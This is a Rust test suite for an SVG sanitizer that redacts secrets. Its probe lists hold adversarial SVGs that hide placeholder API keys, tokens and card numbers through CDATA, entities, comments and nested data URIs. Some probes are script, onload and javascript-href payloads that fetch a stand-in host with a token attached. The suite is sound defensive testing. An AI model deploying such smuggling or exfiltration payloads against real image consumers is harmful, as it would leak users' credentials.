use super::*;
use base64::Engine;
use base64::engine::general_purpose::STANDARD;

const X: &str = r##"xmlns="http://www.w3.org/2000/svg""##;
const SK: &str = "sk_live_51HxyzABCDEF0123456789abcd";

fn sanitize(svg: &str) -> Option<String> {
    Redactor::new().sanitize_svg(svg)
}

/// Every case is dropped, or kept with none of its secrets.
fn safe(name: &str, svg: &str, secrets: &[&str]) {
    if let Some(out) = sanitize(svg) {
        for secret in secrets {
            assert!(!out.contains(secret), "{name}: {secret} survived\n{out}");
        }
    }
}

#[test]
fn the_round_three_probes_are_dropped_or_kept_safe() {
    let cases: [(&str, String, &[&str]); 17] = [
        (
            "cdata-style",
            format!(
                "<svg {X}><style><![CDATA[.a{{fill:url(https://x.test/p.png?token=SECRETTOK9)}}]]></style></svg>"
            ),
            &["SECRETTOK9"],
        ),
        (
            "cdata-text",
            format!("<svg {X}><text><![CDATA[key {SK} api_key=SECRETKEY8]]></text></svg>"),
            &["sk_live_51", "SECRETKEY8"],
        ),
        (
            "hash-attr",
            format!("<svg {X}><g aria-label=\"#order {SK} api_key=SECRETKEY7\"><title>t</title></g></svg>"),
            &["sk_live_51", "SECRETKEY7"],
        ),
        (
            "geometry-text",
            format!(
                "<svg {X}><rect width=\"{SK}\" x=\"api_key=SECRETKEY6\" height=\"4111 1111 1111 1111\"/></svg>"
            ),
            &["sk_live_51", "SECRETKEY6", "4111 1111 1111 1111"],
        ),
        (
            "animate-values",
            format!(
                "<svg {X}><image><animate attributeName=\"href\" values=\"https://x.test/a.png?token=SECRETTOK5\"/></image></svg>"
            ),
            &["SECRETTOK5"],
        ),
        (
            "ns-geometry",
            format!("<svg {X}><g foo:d=\"api_key=SECRETKEY4\"/></svg>"),
            &["SECRETKEY4"],
        ),
        (
            "data-key",
            format!(
                "<svg {X}><g data-api-key=\"Zq8LmN3pQr7Tx2Vw\" data-token=\"opaqueTokenValue123\" data-password=\"hunter2hunter2\"/></svg>"
            ),
            &["Zq8LmN3pQr7Tx2Vw", "opaqueTokenValue123", "hunter2hunter2"],
        ),
        (
            "amp-query",
            format!(
                "<svg {X}><image href=\"https://x.test/p.png?a=1&amp;token=SECRETTOK3\" width=\"1\" height=\"1\"/></svg>"
            ),
            &["SECRETTOK3"],
        ),
        (
            "fill-url",
            format!(
                "<svg {X}><rect fill=\"url(https://x.test/p.png?token=SECRETTOK2)\" width=\"1\" height=\"1\"/></svg>"
            ),
            &["SECRETTOK2"],
        ),
        (
            "title-desc",
            format!("<svg {X}><title>api_key=SECRETKEY3</title><desc>{SK}</desc></svg>"),
            &["SECRETKEY3", "sk_live_51"],
        ),
        (
            "foreign-object",
            format!(
                "<svg {X}><foreignObject width=\"10\" height=\"10\"><div xmlns=\"http://www.w3.org/1999/xhtml\"><input type=\"password\" value=\"hunter2secret\"/><span>{SK}</span></div></foreignObject></svg>"
            ),
            &["hunter2secret", "sk_live_51"],
        ),
        (
            "pi",
            format!("<?xml-stylesheet href=\"https://x.test/s.css?token=SECRETPI1\"?><svg {X}/>"),
            &["SECRETPI1"],
        ),
        (
            "doctype-entity",
            format!(
                "<!DOCTYPE svg [<!ENTITY s \"{SK} api_key=SECRETENT1\">]><svg {X}><text>&s;</text></svg>"
            ),
            &["sk_live_51", "SECRETENT1"],
        ),
        (
            "gt-in-attr",
            format!("<svg {X}><g aria-label=\"a>b api_key=SECRETGT1 {SK}\"/></svg>"),
            &["SECRETGT1", "sk_live_51"],
        ),
        (
            "entity-text",
            format!(
                "<svg {X}><text>sk&#95;live&#95;51HxyzABCDEF0123456789abcd api&#95;key=SECRETENT2</text></svg>"
            ),
            &["SECRETENT2", "51HxyzABCDEF"],
        ),
        (
            "style-in-svg",
            format!("<svg {X}><style>.a{{fill:url(https://x.test/p.png?token=SECRETCSS1)}}</style></svg>"),
            &["SECRETCSS1"],
        ),
        (
            "comment-gt",
            format!("<svg {X}><!-- a>b api_key=SECRETCOM1 --></svg>"),
            &["SECRETCOM1"],
        ),
    ];
    for (name, svg, secrets) in &cases {
        safe(name, svg, secrets);
    }
}

#[test]
fn the_round_four_probes_are_dropped_or_kept_safe() {
    let nested = STANDARD.encode(format!("<svg {X}><text>{SK} api_key=SECRETNEST1</text></svg>"));
    let cases: Vec<(&str, String, Vec<&str>)> = vec![
        (
            "p1-decode-cjk-text",
            format!("<svg {X}><text>R&D研究開発の</text></svg>"),
            vec![],
        ),
        (
            "p1-decode-cjk-attr",
            format!("<svg {X}><g aria-label=\"&日本語のテキスト\"/></svg>"),
            vec![],
        ),
        (
            "p2-doctype-charref",
            format!(
                "<!DOCTYPE svg [<!ENTITY s \"sk&#95;live&#95;51HxyzABCDEF0123456789abcd api&#95;key=SECRETENT3\">]><svg {X}><text>&s;</text></svg>"
            ),
            vec!["51HxyzABCDEF0123456789abcd", "SECRETENT3"],
        ),
        (
            "p3-doctype-split",
            format!(
                "<!DOCTYPE svg [<!ENTITY a \"sk_live_\"><!ENTITY b \"51HxyzABCDEF0123456789abcd\">]><svg {X}><text>&a;&b;</text></svg>"
            ),
            vec!["51HxyzABCDEF0123456789abcd"],
        ),
        (
            "p4-cdata-split",
            format!(
                "<svg {X}><text>sk_live_<![CDATA[51HxyzABCDEF0123456789abcd]]> api_key=<![CDATA[SECRETSPLIT1]]></text></svg>"
            ),
            vec!["51HxyzABCDEF0123456789abcd", "SECRETSPLIT1"],
        ),
        (
            "p5-comment-split",
            format!(
                "<svg {X}><text>sk_live_<!-- -->51HxyzABCDEF0123456789abcd api_key=<!---->SECRETSPLIT2</text></svg>"
            ),
            vec!["51HxyzABCDEF0123456789abcd", "SECRETSPLIT2"],
        ),
        (
            "p6-pi-split",
            format!("<svg {X}><text>api_key=<?x?>SECRETSPLIT3</text></svg>"),
            vec!["SECRETSPLIT3"],
        ),
        (
            "p8-fragment-keyname",
            format!(
                "<svg {X}><g data-api-key=\"#Zq8LmN3pQr7Tx2Vw\" data-token=\"#opaqueTokenValue123\" password=\"#hunter2hunter2\" data-secret=\"#s3cr3tValue99\"/></svg>"
            ),
            vec![
                "Zq8LmN3pQr7Tx2Vw",
                "opaqueTokenValue123",
                "hunter2hunter2",
                "s3cr3tValue99",
            ],
        ),
        (
            "p9-nested-b64",
            format!(
                "<svg {X}><image href=\"data:image/svg+xml;base64,{nested}\" width=\"9\" height=\"9\"/></svg>"
            ),
            vec![nested.as_str()],
        ),
        (
            "p9-nested-pct",
            format!(
                "<svg {X}><image href=\"data:image/svg+xml,%3Csvg%3E%3Ctext%3Eapi_key%3DSECRETNEST2%20{SK}%3C%2Ftext%3E%3C%2Fsvg%3E\"/></svg>"
            ),
            vec!["SECRETNEST2", "51HxyzABCDEF0123456789abcd"],
        ),
        (
            "p9-nested-css",
            format!("<svg {X}><rect style=\"fill:url(data:image/svg+xml;base64,{nested})\"/></svg>"),
            vec![nested.as_str()],
        ),
        (
            "p9-data-text",
            format!("<svg {X}><image href=\"data:text/plain,api_key=SECRETDT1 {SK}\"/></svg>"),
            vec!["SECRETDT1", "51HxyzABCDEF0123456789abcd"],
        ),
        (
            "p10-js-href",
            format!(
                "<svg {X}><a href=\"javascript:fetch('https://x.test/?token=SECRETJS1')\"><text>t</text></a></svg>"
            ),
            vec!["SECRETJS1"],
        ),
        (
            "p11-import",
            format!("<svg {X}><style>@import url(\"https://x.test/s.css?token=SECRETIMP1\");</style></svg>"),
            vec!["SECRETIMP1"],
        ),
        (
            "p13-script",
            format!("<svg {X}><script>fetch(\"https://x.test/?token=SECRETSCR1\")</script></svg>"),
            vec!["SECRETSCR1", "<script"],
        ),
        (
            "p14-set-animate",
            format!(
                "<svg {X}><image><set attributeName=\"href\" to=\"https://x.test/a.png?token=SECRETSET1\"/></image></svg>"
            ),
            vec!["SECRETSET1"],
        ),
        (
            "p15-luhn-x",
            format!(
                "<svg {X}><rect x=\"4111111111111111\" y=\"5555555555554444\" width=\"1\" height=\"1\"/></svg>"
            ),
            vec!["4111111111111111", "5555555555554444"],
        ),
        (
            "p15-luhn-multi",
            format!(
                "<svg {X} viewBox=\"4111 1111 1111 1111\"><polyline points=\"4111 1111 1111 1111\"/><path d=\"M4111111111111111 0\" stroke-dasharray=\"4111111111111111\"/></svg>"
            ),
            vec!["4111111111111111"],
        ),
        (
            "p16-tag-junk",
            format!("<svg {X}><g a=\"1\" {SK} api_key=SECRETJUNK1 b=\"2\"/></svg>"),
            vec!["SECRETJUNK1", "51HxyzABCDEF0123456789abcd"],
        ),
        (
            "p16-close-junk",
            format!("<svg {X}><g></g api_key=SECRETJUNK2></svg>"),
            vec!["SECRETJUNK2"],
        ),
        (
            "p16-elem-name",
            format!("<svg {X}><{SK}/></svg>"),
            vec!["51HxyzABCDEF0123456789abcd"],
        ),
        (
            "p16-attr-name",
            format!("<svg {X}><g {SK}=\"1\"/></svg>"),
            vec!["51HxyzABCDEF0123456789abcd"],
        ),
        (
            "p16-unquoted",
            format!("<svg {X}><g aria-label=api_key=SECRETUNQ1 /></svg>"),
            vec!["SECRETUNQ1"],
        ),
        (
            "p17-decl-junk",
            format!("<?xml version=\"1.0\" api_key=\"SECRETDECL1\" {SK}?><svg {X}/>"),
            vec!["SECRETDECL1", "51HxyzABCDEF0123456789abcd"],
        ),
        (
            "p18-unterminated-cdata",
            format!("<svg {X}><text><![CDATA[{SK} api_key=SECRETUC1</text></svg>"),
            vec!["SECRETUC1", "51HxyzABCDEF0123456789abcd"],
        ),
        (
            "p19-comment-dashes",
            format!("<svg {X}><!-- a -- > api_key=SECRETCOM2 --><!-- b --->api_key=SECRETCOM3</svg>"),
            vec!["SECRETCOM2", "SECRETCOM3"],
        ),
        (
            "p20-nested-cdata",
            format!(
                "<svg {X}><text><![CDATA[a<![CDATA[api_key=SECRETNC1]]>tail api_key=SECRETNC2]]></text></svg>"
            ),
            vec!["SECRETNC1", "SECRETNC2"],
        ),
        (
            "p21-attr-case",
            format!("<svg {X}><image HREF=\"https://x.test/p.png?token=SECRETCASE1\"/></svg>"),
            vec!["SECRETCASE1"],
        ),
        (
            "p22-dup-attr",
            format!("<svg {X}><image href=\"#a\" href=\"https://x.test/p.png?token=SECRETDUP1\"/></svg>"),
            vec!["SECRETDUP1"],
        ),
        (
            "p24-tspan-split",
            format!("<svg {X}><text>sk_live_<tspan>51HxyzABCDEF0123456789abcd</tspan></text></svg>"),
            vec!["51HxyzABCDEF0123456789abcd"],
        ),
        (
            "p25-fragment-secret",
            format!("<svg {X}><use href=\"##{SK}\"/><g id=\"{SK}\"/></svg>"),
            vec!["51HxyzABCDEF0123456789abcd"],
        ),
        (
            "p26-zero-pad-charref",
            format!(
                "<svg {X}><g aria-label=\"sk&#000000095;live&#000000095;51HxyzABCDEF0123456789abcd\"/></svg>"
            ),
            vec!["51HxyzABCDEF0123456789abcd"],
        ),
        (
            "p30-css-escape",
            format!("<svg {X}><rect fill=\"\\75 rl(https://x.test/p.png?token=SECRETESC1)\"/></svg>"),
            vec!["SECRETESC1"],
        ),
        (
            "p31-email",
            format!("<svg {X}><text>jane.doe@example.com</text></svg>"),
            vec!["jane.doe@example.com"],
        ),
        (
            "p32-onload",
            format!(
                "<svg {X} onload=\"fetch('https://x.test/?token=SECRETON1')\"><g onclick=\"k='{SK}'\"/></svg>"
            ),
            vec!["SECRETON1", "51HxyzABCDEF0123456789abcd"],
        ),
        (
            "p33-xmlns-uri",
            format!("<svg {X} xmlns:a=\"https://x.test/ns?token=SECRETNS1\"/>"),
            vec!["SECRETNS1"],
        ),
    ];
    for (name, svg, secrets) in &cases {
        safe(name, svg, secrets);
    }
    // Everything there is more than a drawing: dropped, not kept safe.
    for (name, svg, _) in &cases {
        assert_eq!(sanitize(svg), None, "{name} should be dropped");
    }
}

#[test]
fn common_icon_sets_come_through() {
    let identical = [
        // Material Symbols.
        r##"<svg xmlns="http://www.w3.org/2000/svg" height="24px" viewBox="0 -960 960 960" width="24px" fill="#e8eaed"><path d="M480-480q-66 0-113-47t-47-113q0-66 47-113t113-47q66 0 113 47t47 113q0 66-47 113t-113 47ZM160-160v-112q0-34 17.5-62.5T224-378q62-31 126-46.5T480-440q66 0 130 15.5T736-378q29 15 46.5 43.5T800-272v112H160Z"/></svg>"##,
        // Material Icons (older).
        r##"<svg xmlns="http://www.w3.org/2000/svg" height="24" viewBox="0 0 24 24" width="24"><path d="M0 0h24v24H0z" fill="none"/><path d="M19 6.41L17.59 5 12 10.59 6.41 5 5 6.41 10.59 12 5 17.59 6.41 19 12 13.41 17.59 19 19 17.59 13.41 12z"/></svg>"##,
        // Lucide / Feather.
        r##"<svg xmlns="http://www.w3.org/2000/svg" width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" class="lucide lucide-x"><path d="M18 6 6 18"/><path d="m6 6 12 12"/></svg>"##,
        // Bootstrap Icons.
        r##"<svg xmlns="http://www.w3.org/2000/svg" width="16" height="16" fill="currentColor" class="bi bi-check-circle" viewBox="0 0 16 16"><path d="M8 15A7 7 0 1 1 8 1a7 7 0 0 1 0 14m0 1A8 8 0 1 0 8 0a8 8 0 0 0 0 16"/><path d="m10.97 4.97-.02.022-3.473 4.425-2.093-2.094a.75.75 0 0 0-1.06 1.06L6.97 11.03a.75.75 0 0 0 1.079-.02l3.992-4.99a.75.75 0 0 0-1.071-1.05"/></svg>"##,
        // Shapes, gradients, clip paths and references.
        r##"<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 24 24"><defs><linearGradient id="g-1" x1="0" y1="0" x2="1" y2="1" gradientTransform="rotate(45 0.5 0.5)"><stop offset="0" stop-color="#4285F4"/><stop offset="1" stop-color="rgb(52, 168, 83)" stop-opacity=".5"/></linearGradient><clipPath id="c"><rect width="24" height="24" rx="4"/></clipPath><symbol id="dot" viewBox="0 0 2 2"><circle cx="1" cy="1" r="1"/></symbol></defs><g clip-path="url(#c)" style="fill: url(#g-1); stroke-width: 1.5"><ellipse cx="12" cy="12" rx="10" ry="6"/><polygon points="0,0 4,0 2,3"/><use xlink:href="#dot" x="2" y="2"/></g></svg>"##,
    ];
    for svg in identical {
        assert_eq!(sanitize(svg).as_deref(), Some(svg));
    }
    // Font Awesome's licence comment, and Heroicons' data-slot, are left out.
    let fa = r##"<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 512 512"><!--! Font Awesome Free 6.5.1 by @fontawesome - https://fontawesome.com License - https://fontawesome.com/license/free Copyright 2023 Fonticons, Inc. --><path d="M256 512A256 256 0 1 0 256 0a256 256 0 1 0 0 512z"/></svg>"##;
    assert_eq!(
        sanitize(fa).as_deref(),
        Some(
            r##"<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 512 512"><path d="M256 512A256 256 0 1 0 256 0a256 256 0 1 0 0 512z"/></svg>"##
        )
    );
    let hero = r##"<svg xmlns="http://www.w3.org/2000/svg" fill="none" viewBox="0 0 24 24" stroke-width="1.5" stroke="currentColor" aria-hidden="true" data-slot="icon">
  <path stroke-linecap="round" stroke-linejoin="round" d="M6 18 18 6M6 6l12 12"/>
</svg>"##;
    assert_eq!(
        sanitize(hero).as_deref(),
        Some(
            r##"<svg xmlns="http://www.w3.org/2000/svg" fill="none" viewBox="0 0 24 24" stroke-width="1.5" stroke="currentColor" aria-hidden="true">
  <path stroke-linecap="round" stroke-linejoin="round" d="M6 18 18 6M6 6l12 12"/>
</svg>"##
        )
    );
    // The XML declaration is written out as the canonical one; single quotes become double.
    assert_eq!(
        sanitize("<?xml version='1.0'\n encoding='utf-8' standalone='no'?>\n<svg xmlns='http://www.w3.org/2000/svg'/>").as_deref(),
        Some(r##"<?xml version="1.0" encoding="UTF-8"?><svg xmlns="http://www.w3.org/2000/svg"/>"##)
    );
}

#[test]
fn an_image_is_kept_only_as_a_fragment_or_a_binary_data_image() {
    let png =
        "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR4nGNgYGD4DwABBAEAwS2OUAAAAABJRU5ErkJggg==";
    let kept =
        format!("<svg {X}><image href=\"data:image/png;base64,{png}\" width=\"1\" height=\"1\"/></svg>");
    assert_eq!(sanitize(&kept).as_deref(), Some(kept.as_str()));
    for href in [
        format!("data:image/jpeg;base64,{png}"),
        "data:image/png;base64,PGh0bWw+".to_string(),
        "https://x.test/a.png".to_string(),
        "a.png".to_string(),
    ] {
        assert_eq!(
            sanitize(&format!("<svg {X}><image href=\"{href}\"/></svg>")),
            None,
            "{href}"
        );
    }
}

#[test]
fn unterminated_constructs_are_dropped_in_linear_time() {
    let n = 200_000;
    let x = format!("<svg {X}>");
    for unit in [
        "<!-- a>",
        "<![CDATA[a>",
        "<?a>",
        "<!DOCTYPE [>",
        "<a \"b>",
        "<g a=\"",
        "&",
    ] {
        let svg = format!("{x}{}</svg>", unit.repeat(n / unit.len()));
        let started = std::time::Instant::now();
        assert_eq!(sanitize(&svg), None, "{unit}");
        assert!(
            started.elapsed() < std::time::Duration::from_secs(5),
            "{unit}: {:?}",
            started.elapsed()
        );
    }
    let paths = format!(
        "{x}{}</svg>",
        "<path d=\"M12 2l3 7h7l-5.5 4.5 2 7.5z\" fill=\"#F2C14E\"/>".repeat(n / 48)
    );
    let started = std::time::Instant::now();
    assert!(sanitize(&paths).is_some());
    assert!(
        started.elapsed() < std::time::Duration::from_secs(5),
        "{:?}",
        started.elapsed()
    );
}

#[test]
fn many_attributes_are_read_in_linear_time() {
    // A megabyte of distinct data-* attributes, then of plain attributes.
    let many = |prefix: &str| {
        let attributes: String = (0..1_000_000 / 16)
            .map(|i| format!(" {prefix}{i}=\"1\""))
            .collect();
        format!("<svg {X}><g{attributes}/></svg>")
    };
    for svg in [many("data-a"), many("x")] {
        let started = std::time::Instant::now();
        assert_eq!(sanitize(&svg), None);
        assert!(
            started.elapsed() < std::time::Duration::from_secs(2),
            "{:?}",
            started.elapsed()
        );
    }
    // Up to 64 on a tag is fine.
    let attributes: String = (0..60).map(|i| format!(" data-a{i}=\"1\"")).collect();
    assert!(sanitize(&format!("<svg {X}><g{attributes}/></svg>")).is_some());
}

#[test]
fn titles_and_descriptions_are_left_out_with_their_text() {
    let svg = format!(
        "<svg {X}><title id=\"t\">api_key=SECRETTITLE1 <b>x</b></title><desc/><path d=\"M0 0h1\"/><desc>card 4111 1111 1111 1111</desc></svg>"
    );
    assert_eq!(
        sanitize(&svg).as_deref(),
        Some(format!("<svg {X}><path d=\"M0 0h1\"/></svg>").as_str())
    );
    // One that never ends drops the asset.
    assert_eq!(sanitize(&format!("<svg {X}><title>x</svg>")), None);
}

#[test]
fn a_dropped_asset_counts_no_redaction() {
    let mut r = Redactor::new();
    assert_eq!(r.sanitize_svg(&format!("<svg {X}><g id=\"{SK}\"/></svg>")), None);
    assert_eq!(r.count(), 0);
}
